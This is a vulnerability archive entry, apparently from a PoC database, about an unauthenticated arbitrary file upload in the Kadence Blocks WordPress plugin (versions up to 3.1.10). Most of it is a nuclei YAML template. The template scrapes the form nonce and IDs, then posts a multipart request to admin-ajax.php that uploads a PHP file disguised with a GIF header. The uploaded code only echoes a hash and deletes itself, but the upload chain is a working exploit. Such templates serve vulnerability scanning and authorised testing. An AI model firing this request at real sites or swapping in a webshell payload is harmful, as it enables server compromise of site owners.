---
title: 'wp-kadence-blocks-rce: WordPress Gutenberg Blocks Plugin <= 3.1.10 - Arbitrary File Upload'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress Gutenberg Blocks Plugin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-kadence-blocks-rce.yaml
biupoc_url: https://poc.biu.life/ti/ZjAHroLHDIZ-k-3ILlYJobaoZ3dwiepP5lsrazDnQ_4srJGIt5dFKkShcfIDmbzeUf4soCm8o5vwbmG6Pcy1ZvqVRr17S1uVi6bRez4YulmnlfxhYZMndKbp7coBftJDSbCzfpyMvAawJM1K5cg
references:
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/kadence-blocks/kadence-blocks-3110-unauthenticated-arbitrary-file-upload
- https://patchstack.com/database/wordpress/plugin/kadence-blocks/vulnerability/wordpress-gutenberg-blocks-by-kadence-blocks-page-builder-plugin-3-1-10-unauthenticated-arbitry-file-upload-vulnerability
- https://wptavern.com/kadence-blocks-3-1-11-patches-critical-vulnerability
- https://www.pluginvulnerabilities.com/2023/08/07/code-that-leads-to-arbitrary-file-upload-vulnerability-in-stellarwps-kadence-blocks-has-been-there-for-5-months/
- https://www.hostaan.fi/en/news/Critical-vulnerability-in-WordPress-Gutenberg-Blocks-by-Kadence-Blocks-Plugin/
- https://fortiguard.fortinet.com/encyclopedia/ips/53601
---

# wp-kadence-blocks-rce: WordPress Gutenberg Blocks Plugin <= 3.1.10 - Arbitrary File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ZjAHroLHDIZ-k-3ILlYJobaoZ3dwiepP5lsrazDnQ_4srJGIt5dFKkShcfIDmbzeUf4soCm8o5vwbmG6Pcy1ZvqVRr17S1uVi6bRez4YulmnlfxhYZMndKbp7coBftJDSbCzfpyMvAawJM1K5cg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress Gutenberg Blocks Plugin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The Kadence Blocks for WordPress is vulnerable to arbitrary file uploads due to missing file type validation in the process_fields function in versions up to, and including, 3.1.10. This makes it possible for unauthenticated attackers to upload arbitrary files on the affected site's server which may make remote code execution possible.

## PoC

```yaml
id: wp-kadence-blocks-rce

info:
  name: WordPress Gutenberg Blocks Plugin <= 3.1.10 - Arbitrary File Upload
  author: theamanrawat
  severity: critical
  description: |
    The Kadence Blocks for WordPress is vulnerable to arbitrary file uploads due to missing file type validation in the process_fields function in versions up to, and including, 3.1.10. This makes it possible for unauthenticated attackers to upload arbitrary files on the affected site's server which may make remote code execution possible.
  remediation: Fixed in 3.1.11
  reference:
    - https://wordpress.org/plugins/kadence-blocks/
    - https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/kadence-blocks/kadence-blocks-3110-unauthenticated-arbitrary-file-upload
  classification:
    cwe-id: CWE-94,CWE-434
  metadata:
    verified: true
    max-request: 2
    publicwww-query: "/wp-content/plugins/kadence-blocks/"
  tags: rce,wpscan,wordpress,wp-plugin,wp,kadence-blocks,fileupload,intrusive,vuln

variables:
  str: "{{to_lower(rand_text_alpha(5))}}"
  email: "{{rand_base(8)}}@{{rand_base(5)}}.com"
  filename: "{{to_lower(rand_text_alpha(5))}}"
  string: "wp-kadence-blocks-rce"

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /wp-admin/admin-ajax.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: multipart/form-data; boundary=---------------------------8779924633391890046425977712

        -----------------------------8779924633391890046425977712
        Content-Disposition: form-data; name="fieldfb0b94-aa"

        {{str}}
        -----------------------------8779924633391890046425977712
        Content-Disposition: form-data; name="fieldec6f26-c7"

        {{email}}
        -----------------------------8779924633391890046425977712
        Content-Disposition: form-data; name="fieldc9b894-4c"

        {{str}}
        -----------------------------8779924633391890046425977712
        Content-Disposition: form-data; name="field983473-0a"; filename="{{filename}}.php"
        Content-Type: application/x-php

        GIF89a

        <?php echo md5("{{string}}");unlink(__FILE__);?>
        -----------------------------8779924633391890046425977712
        Content-Disposition: form-data; name="_kb_adv_form_post_id"

        {{post_id}}
        -----------------------------8779924633391890046425977712
        Content-Disposition: form-data; name="action"

        kb_process_advanced_form_submit
        -----------------------------8779924633391890046425977712
        Content-Disposition: form-data; name="_kb_adv_form_id"

        {{form_id}}
        -----------------------------8779924633391890046425977712
        Content-Disposition: form-data; name="_kb_form_verify"

        {{nonce}}
        -----------------------------8779924633391890046425977712--

    matchers:
      - type: dsl
        dsl:
          - 'status_code_2 == 200'
          - 'contains(header_2, "application/json")'
          - 'contains_all(body_2, "Submission Success, Thanks for getting in touch!", "success\":true")'
        condition: and

    extractors:
      - type: regex
        name: nonce
        part: body_1
        group: 1
        regex:
          - 'kb_adv_form_params\s*=\s*{[^}]*"nonce"\s*:\s*"([^"]*)"'
        internal: true

      - type: regex
        name: form_id
        part: body_1
        group: 1
        regex:
          - 'name="_kb_adv_form_id" value="([^"]*)"'
        internal: true

      - type: regex
        name: post_id
        part: body_1
        group: 1
        regex:
          - 'name="_kb_adv_form_post_id" value="([^"]*)"'
        internal: true
# digest: 4a0a0047304502203aa5398f5bb2a6e6820ad56787280104ff37c3ddb97cfbe17a886d90904131cd022100dd37d13f746b67d4fe1a38ab7ea22396e9d94a3a718ea9dfca0baff707d31fef:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-kadence-blocks-rce-wordpress-gutenberg-blocks-plugin-3-1-10-arbitrary-file-upload.yaml`](../../pocs/2025/2025_wp-kadence-blocks-rce-wordpress-gutenberg-blocks-plugin-3-1-10-arbitrary-file-upload.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-kadence-blocks-rce.yaml
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/kadence-blocks/kadence-blocks-3110-unauthenticated-arbitrary-file-upload
- https://patchstack.com/database/wordpress/plugin/kadence-blocks/vulnerability/wordpress-gutenberg-blocks-by-kadence-blocks-page-builder-plugin-3-1-10-unauthenticated-arbitry-file-upload-vulnerability
- https://wptavern.com/kadence-blocks-3-1-11-patches-critical-vulnerability
- https://www.pluginvulnerabilities.com/2023/08/07/code-that-leads-to-arbitrary-file-upload-vulnerability-in-stellarwps-kadence-blocks-has-been-there-for-5-months/
- https://www.hostaan.fi/en/news/Critical-vulnerability-in-WordPress-Gutenberg-Blocks-by-Kadence-Blocks-Plugin/
- https://fortiguard.fortinet.com/encyclopedia/ips/53601
